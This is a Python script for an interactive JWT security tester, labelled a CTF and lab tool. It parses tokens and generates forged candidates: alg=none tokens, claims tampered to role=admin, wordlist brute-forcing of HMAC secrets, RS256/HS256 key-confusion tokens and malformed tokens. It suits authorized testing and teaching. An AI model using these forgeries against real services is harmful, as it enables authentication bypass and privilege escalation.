#!/usr/bin/env python3

import base64
import hashlib
import json
import re
import sys
import time
from pathlib import Path

try:
    import jwt
except ImportError:
    print("[-] Missing dependencies")
    print("    pip install PyJWT cryptography")
    sys.exit(1)


# ============================================================
# GLOBAL STATE
# ============================================================

TOKEN = None
HEADER = None
PAYLOAD = None

RESULTS = []
GENERATED_TOKENS = []


# ============================================================
# UI
# ============================================================

def banner():
    print(r"""
╔══════════════════════════════════════════════════════════════╗
║                    JWT SECURITY TESTER                      ║
║                       CTF / LAB TOOL                        ║
╚══════════════════════════════════════════════════════════════╝
""")


def section(title):
    print()
    print("=" * 70)
    print(title)
    print("=" * 70)


def pause():
    input("\n[ENTER] Continue...")


def finding(message):
    print(f"[!] {message}")
    RESULTS.append(message)


def info(message):
    print(f"[+] {message}")


# ============================================================
# BASE64 / JSON
# ============================================================

def b64_decode(value):
    try:
        value += "=" * (-len(value) % 4)
        return base64.urlsafe_b64decode(value)
    except Exception:
        return None


def b64_encode(value):
    return base64.urlsafe_b64encode(value).rstrip(b"=").decode()


def decode_json_segment(segment):
    raw = b64_decode(segment)

    if raw is None:
        return None, None

    try:
        return json.loads(raw.decode()), raw
    except Exception:
        return None, raw


# ============================================================
# TOKEN PARSER
# ============================================================

def parse_token(token):
    global HEADER, PAYLOAD

    parts = token.split(".")

    section("JWT STRUCTURE")

    print(f"Segments: {len(parts)}")

    for i, part in enumerate(parts):
        print(f"  [{i}] {len(part)} bytes")

    if len(parts) != 3:
        finding(
            f"Non-standard JWT structure: {len(parts)} segments"
        )

    HEADER = None
    PAYLOAD = None

    # -------------------------
    # Header
    # -------------------------

    if len(parts) >= 1:

        HEADER, raw = decode_json_segment(parts[0])

        print("\nHEADER:")

        if HEADER is None:

            finding("Header is not valid JSON")

            if raw:
                print(f"  Raw: {raw!r}")

        else:
            print(json.dumps(HEADER, indent=4))

    # -------------------------
    # Payload
    # -------------------------

    if len(parts) >= 2:

        PAYLOAD, raw = decode_json_segment(parts[1])

        print("\nPAYLOAD:")

        if PAYLOAD is None:

            finding("Payload is not valid JSON")

            if raw:
                print(f"  Raw: {raw!r}")

        else:
            print(json.dumps(PAYLOAD, indent=4))

    # -------------------------
    # Signature
    # -------------------------

    if len(parts) >= 3:

        signature = b64_decode(parts[2])

        print("\nSIGNATURE:")

        if signature is None:

            finding("Signature is not valid base64url")

        else:

            print(f"  Signature bytes: {len(signature)}")

            if len(signature) == 0:
                finding("JWT contains an empty signature")


# ============================================================
# HEADER ANALYSIS
# ============================================================

def header_analysis():

    section("HEADER ANALYSIS")

    if not isinstance(HEADER, dict):
        print("[-] No valid JSON header")
        return

    alg = HEADER.get("alg")
    typ = HEADER.get("typ")

    print(f"alg : {alg}")
    print(f"typ : {typ}")

    if "kid" in HEADER:
        print(f"kid : {HEADER['kid']}")

    if "jku" in HEADER:
        print(f"jku : {HEADER['jku']}")

    if "jwk" in HEADER:
        print("jwk : present")

    if "x5u" in HEADER:
        print(f"x5u : {HEADER['x5u']}")

    # -------------------------
    # alg
    # -------------------------

    if alg is None:
        finding("Missing alg header")

    elif str(alg).lower() == "none":

        finding("alg=none")

    elif str(alg).upper() in (
        "HS256",
        "HS384",
        "HS512"
    ):

        info("HMAC algorithm")

    elif str(alg).upper() in (
        "RS256",
        "RS384",
        "RS512"
    ):

        info("RSA algorithm")

    elif str(alg).upper() in (
        "ES256",
        "ES384",
        "ES512"
    ):

        info("ECDSA algorithm")

    # -------------------------
    # Interesting headers
    # -------------------------

    if "kid" in HEADER:
        finding(
            "kid header present - inspect how the application resolves keys"
        )

    if "jku" in HEADER:
        finding(
            "jku header present - inspect whether remote JWK sources are trusted"
        )

    if "jwk" in HEADER:
        finding(
            "Embedded jwk header present"
        )

    if "x5u" in HEADER:
        finding(
            "x5u header present - inspect certificate URL handling"
        )


# ============================================================
# PAYLOAD ANALYSIS
# ============================================================

def payload_analysis():

    section("PAYLOAD ANALYSIS")

    if not isinstance(PAYLOAD, dict):

        print("[-] Payload isn't a JSON object")
        return

    interesting = [
        "sub",
        "user",
        "username",
        "uid",
        "id",
        "role",
        "roles",
        "admin",
        "is_admin",
        "scope",
        "permissions",
        "email",
        "iss",
        "aud",
        "exp",
        "nbf",
        "iat",
        "jti"
    ]

    for key in interesting:

        if key in PAYLOAD:
            print(f"{key:15}: {PAYLOAD[key]!r}")

    now = int(time.time())

    # -------------------------
    # exp
    # -------------------------

    if "exp" not in PAYLOAD:

        finding("No exp claim")

    else:

        try:

            exp = int(PAYLOAD["exp"])

            if exp < now:
                finding("Token is expired")
            else:
                print(
                    f"\n[+] Token expires in {exp - now} seconds"
                )

        except Exception:

            finding("exp claim is not numeric")

    # -------------------------
    # nbf
    # -------------------------

    if "nbf" in PAYLOAD:

        try:

            nbf = int(PAYLOAD["nbf"])

            if nbf > now:
                finding("Token is not currently valid (nbf)")

        except Exception:

            finding("nbf claim is not numeric")

    # -------------------------
    # iat
    # -------------------------

    if "iat" in PAYLOAD:

        try:

            iat = int(PAYLOAD["iat"])

            if iat > now:
                finding("iat is in the future")

        except Exception:

            finding("iat claim is not numeric")


# ============================================================
# ALG NONE
# ============================================================

def test_alg_none():

    section("ALG=NONE TEST")

    if not isinstance(HEADER, dict):
        print("[-] No valid header")
        return

    if not isinstance(PAYLOAD, dict):
        print("[-] Payload isn't JSON")
        return

    header = dict(HEADER)

    header["alg"] = "none"

    h = b64_encode(
        json.dumps(
            header,
            separators=(",", ":")
        ).encode()
    )

    p = b64_encode(
        json.dumps(
            PAYLOAD,
            separators=(",", ":")
        ).encode()
    )

    candidate = f"{h}.{p}."

    GENERATED_TOKENS.append(
        ("alg=none", candidate)
    )

    print("\nGenerated candidate:\n")
    print(candidate)

    print("""
[!] This candidate has NO signature.

    A correctly configured verifier should reject it.
    Test the candidate only against your authorized lab target.
""")

    finding(
        "Generated alg=none candidate"
    )


# ============================================================
# CLAIM MANIPULATION
# ============================================================

def claim_manipulation():

    section("CLAIM MANIPULATION")

    if not isinstance(PAYLOAD, dict):

        print("[-] Payload isn't JSON")
        return

    print("\nCurrent payload:")
    print(json.dumps(PAYLOAD, indent=4))

    print("\nExamples:")
    print("  role=admin")
    print("  admin=true")
    print("  username=administrator")
    print("  exp=9999999999")

    changes = input(
        "\nEnter changes separated by commas: "
    ).strip()

    if not changes:
        return

    modified = dict(PAYLOAD)

    for change in changes.split(","):

        if "=" not in change:
            print(f"[-] Invalid: {change}")
            continue

        key, value = change.split("=", 1)

        key = key.strip()
        value = value.strip()

        try:
            value = json.loads(value)
        except Exception:
            pass

        modified[key] = value

    parts = TOKEN.split(".")

    if len(parts) != 3:
        print("[-] Original token isn't a normal 3-part JWT")
        return

    new_payload = b64_encode(
        json.dumps(
            modified,
            separators=(",", ":")
        ).encode()
    )

    candidate = (
        f"{parts[0]}.{new_payload}.{parts[2]}"
    )

    GENERATED_TOKENS.append(
        ("modified claims", candidate)
    )

    print("\nGenerated token:\n")
    print(candidate)

    print(
        "\n[!] Original signature was retained."
        "\n    Normally this should cause verification failure."
    )


# ============================================================
# WEAK SECRET
# ============================================================

def weak_secret_test():

    section("HS256 / HMAC SECRET TEST")

    if not isinstance(HEADER, dict):
        return

    alg = str(
        HEADER.get("alg", "")
    ).upper()

    if alg not in (
        "HS256",
        "HS384",
        "HS512"
    ):

        print(
            f"[-] Current algorithm is {alg}"
        )

        print(
            "    This test is intended for HMAC JWTs."
        )

        return

    print("\nA wordlist is required for this test.")

    wordlist = input(
        "Wordlist path: "
    ).strip()

    if not wordlist:
        return

    path = Path(wordlist)

    if not path.is_file():

        print(
            f"[-] File doesn't exist: {wordlist}"
        )

        return

    print(
        f"\n[+] Testing: {wordlist}"
    )

    try:
        secrets = path.read_text(
            errors="ignore"
        ).splitlines()

    except Exception as e:

        print(f"[-] Read failed: {e}")
        return

    tested = 0

    for secret in secrets:

        secret = secret.strip()

        if not secret:
            continue

        tested += 1

        try:

            jwt.decode(
                TOKEN,
                secret,
                algorithms=[alg]
            )

            print(
                f"\n[!!!] MATCHING SECRET: {secret!r}"
            )

            finding(
                "HMAC signing secret recovered"
            )

            return

        except jwt.InvalidSignatureError:

            continue

        except Exception:

            continue

    print(
        f"\n[-] No matching secret found"
        f" after {tested} candidates."
    )


# ============================================================
# RSA INFORMATION
# ============================================================

def rsa_test_menu():

    section("RSA JWT TESTS")

    if not isinstance(HEADER, dict):

        print("[-] No valid JWT header")
        return

    alg = str(
        HEADER.get("alg", "")
    ).upper()

    print(f"Current algorithm: {alg}")

    print("""
1. Provide RSA private key and create RS256 token
2. Provide RSA public key and create HS256 confusion candidate
3. Back
""")

    choice = input("> ").strip()

    if choice == "1":

        rsa_private_forge()

    elif choice == "2":

        rsa_public_confusion()


# ============================================================
# RSA PRIVATE KEY
# ============================================================

def rsa_private_forge():

    section("RS256 TOKEN GENERATION")

    key_path = input(
        "RSA private-key path: "
    ).strip()

    if not key_path:
        return

    if not Path(key_path).is_file():

        print("[-] File doesn't exist")
        return

    if not isinstance(PAYLOAD, dict):

        payload = {}

    else:

        payload = dict(PAYLOAD)

    print(
        "\nCurrent role:",
        payload.get("role", "<none>")
    )

    role = input(
        "Role for generated token [admin]: "
    ).strip()

    if not role:
        role = "admin"

    payload["role"] = role

    try:

        private_key = Path(
            key_path
        ).read_text()

        token = jwt.encode(
            payload,
            private_key,
            algorithm="RS256",
            headers={
                "typ": "JWT",
                "alg": "RS256"
            }
        )

        GENERATED_TOKENS.append(
            ("RS256 private-key token", token)
        )

        print("\nGenerated token:\n")
        print(token)

    except Exception as e:

        print(
            f"[-] Signing failed: {e}"
        )


# ============================================================
# RSA PUBLIC KEY / HMAC CONFUSION
# ============================================================

def rsa_public_confusion():

    section("HS256 / RS256 KEY CONFUSION")

    key_path = input(
        "RSA public-key path: "
    ).strip()

    if not key_path:
        return

    if not Path(key_path).is_file():

        print("[-] File doesn't exist")
        return

    if not isinstance(PAYLOAD, dict):

        payload = {}

    else:

        payload = dict(PAYLOAD)

    role = input(
        "Role for candidate [admin]: "
    ).strip()

    if not role:
        role = "admin"

    payload["role"] = role

    try:

        public_key = Path(
            key_path
        ).read_bytes()

        token = jwt.encode(
            payload,
            public_key,
            algorithm="HS256",
            headers={
                "typ": "JWT",
                "alg": "HS256"
            }
        )

        GENERATED_TOKENS.append(
            ("HS256/RS256 confusion candidate", token)
        )

        print("\nCandidate:\n")
        print(token)

        print("""
[!] This is only useful against a verifier that incorrectly
    allows HS256 while using an RSA public key as the HMAC secret.

    A correctly configured verifier should reject the token.
""")

    except Exception as e:

        print(
            f"[-] Generation failed: {e}"
        )


# ============================================================
# KID / JKU / JWK
# ============================================================

def header_key_analysis():

    section("KEY HEADER ANALYSIS")

    if not isinstance(HEADER, dict):

        print("[-] No valid header")
        return

    for key in (
        "kid",
        "jku",
        "jwk",
        "x5u",
        "x5c"
    ):

        if key in HEADER:

            print(
                f"\n{key}:"
            )

            print(
                json.dumps(
                    HEADER[key],
                    indent=4
                )
                if isinstance(
                    HEADER[key],
                    (dict, list)
                )
                else HEADER[key]
            )

    if "kid" in HEADER:

        print("""
[!] kid is attacker-controlled input.

    During an authorized assessment, inspect how the
    server maps kid -> signing key.
""")

    if "jku" in HEADER:

        print("""
[!] jku is present.

    Determine whether the verifier restricts trusted JWK
    locations.
""")

    if "jwk" in HEADER:

        print("""
[!] Embedded JWK is present.

    Determine whether the application blindly trusts
    keys supplied inside the token.
""")


# ============================================================
# MALFORMED TOKEN GENERATOR
# ============================================================

def malformed_tests():

    section("MALFORMED JWT CANDIDATES")

    if not isinstance(HEADER, dict):
        print("[-] Need a valid header")
        return

    header = b64_encode(
        json.dumps(
            HEADER,
            separators=(",", ":")
        ).encode()
    )

    candidates = []

    candidates.append(
        (
            "header only",
            header
        )
    )

    candidates.append(
        (
            "header + empty payload",
            f"{header}."
        )
    )

    candidates.append(
        (
            "header + gibberish payload",
            f"{header}.GIBBERISH.signature"
        )
    )

    candidates.append(
        (
            "empty signature",
            f"{header}.{b64_encode(b'{}')}."
        )
    )

    candidates.append(
        (
            "two segments",
            f"{header}.{b64_encode(b'{}')}"
        )
    )

    for name, candidate in candidates:

        print(f"\n[{name}]")
        print(candidate)

        GENERATED_TOKENS.append(
            (name, candidate)
        )

    print("""
[!] These are parser-behavior candidates.

    The interesting result is whether the target rejects
    malformed tokens consistently.
""")


# ============================================================
# GENERATED TOKEN LIST
# ============================================================

def show_generated():

    section("GENERATED TOKENS")

    if not GENERATED_TOKENS:

        print("[-] No generated tokens")
        return

    for i, (name, token) in enumerate(
        GENERATED_TOKENS,
        1
    ):

        print(
            f"\n[{i}] {name}"
        )

        print(token)


# ============================================================
# FINGERPRINT
# ============================================================

def fingerprint():

    section("TOKEN FINGERPRINT")

    digest = hashlib.sha256(
        TOKEN.encode()
    ).hexdigest()

    print(
        f"SHA256: {digest}"
    )


# ============================================================
# SUMMARY
# ============================================================

def summary():

    section("ASSESSMENT SUMMARY")

    if not RESULTS:

        print(
            "No potential findings recorded."
        )

    else:

        for i, result in enumerate(
            RESULTS,
            1
        ):

            print(
                f"[{i}] {result}"
            )

    print(
        f"\nGenerated candidates: "
        f"{len(GENERATED_TOKENS)}"
    )


# ============================================================
# MENU
# ============================================================

def menu():

    while True:

        print("""
╔══════════════════════════════════════════════════════════════╗
║                        TEST MENU                             ║
╠══════════════════════════════════════════════════════════════╣
║  1. Re-analyze JWT                                          ║
║  2. Header analysis                                         ║
║  3. Payload / claims analysis                              ║
║  4. alg=none candidate                                     ║
║  5. Claim manipulation                                     ║
║  6. HS256 weak-secret test                                ║
║  7. RSA tests                                               ║
║  8. kid / jku / jwk / x5u analysis                         ║
║  9. Malformed / gibberish candidates                       ║
║ 10. Show generated tokens                                  ║
║ 11. Token fingerprint                                      ║
║ 12. Show findings                                          ║
║  0. Exit                                                   ║
╚══════════════════════════════════════════════════════════════╝
""")

        choice = input(
            "jwt> "
        ).strip()

        if choice == "1":

            parse_token(TOKEN)
            pause()

        elif choice == "2":

            header_analysis()
            pause()

        elif choice == "3":

            payload_analysis()
            pause()

        elif choice == "4":

            test_alg_none()
            pause()

        elif choice == "5":

            claim_manipulation()
            pause()

        elif choice == "6":

            weak_secret_test()
            pause()

        elif choice == "7":

            rsa_test_menu()
            pause()

        elif choice == "8":

            header_key_analysis()
            pause()

        elif choice == "9":

            malformed_tests()
            pause()

        elif choice == "10":

            show_generated()
            pause()

        elif choice == "11":

            fingerprint()
            pause()

        elif choice == "12":

            summary()
            pause()

        elif choice == "0":

            summary()

            print(
                "\n[+] Exiting."
            )

            break

        else:

            print(
                "[-] Invalid option"
            )


# ============================================================
# MAIN
# ============================================================

def main():

    global TOKEN

    banner()

    print(
        "Enter the JWT you want to analyze."
    )

    TOKEN = input(
        "\nJWT> "
    ).strip()

    if not TOKEN:

        print(
            "[-] No token supplied"
        )

        return

    # Automatically perform initial analysis

    parse_token(TOKEN)

    header_analysis()

    payload_analysis()

    fingerprint()

    pause()

    menu()


if __name__ == "__main__":
    main()

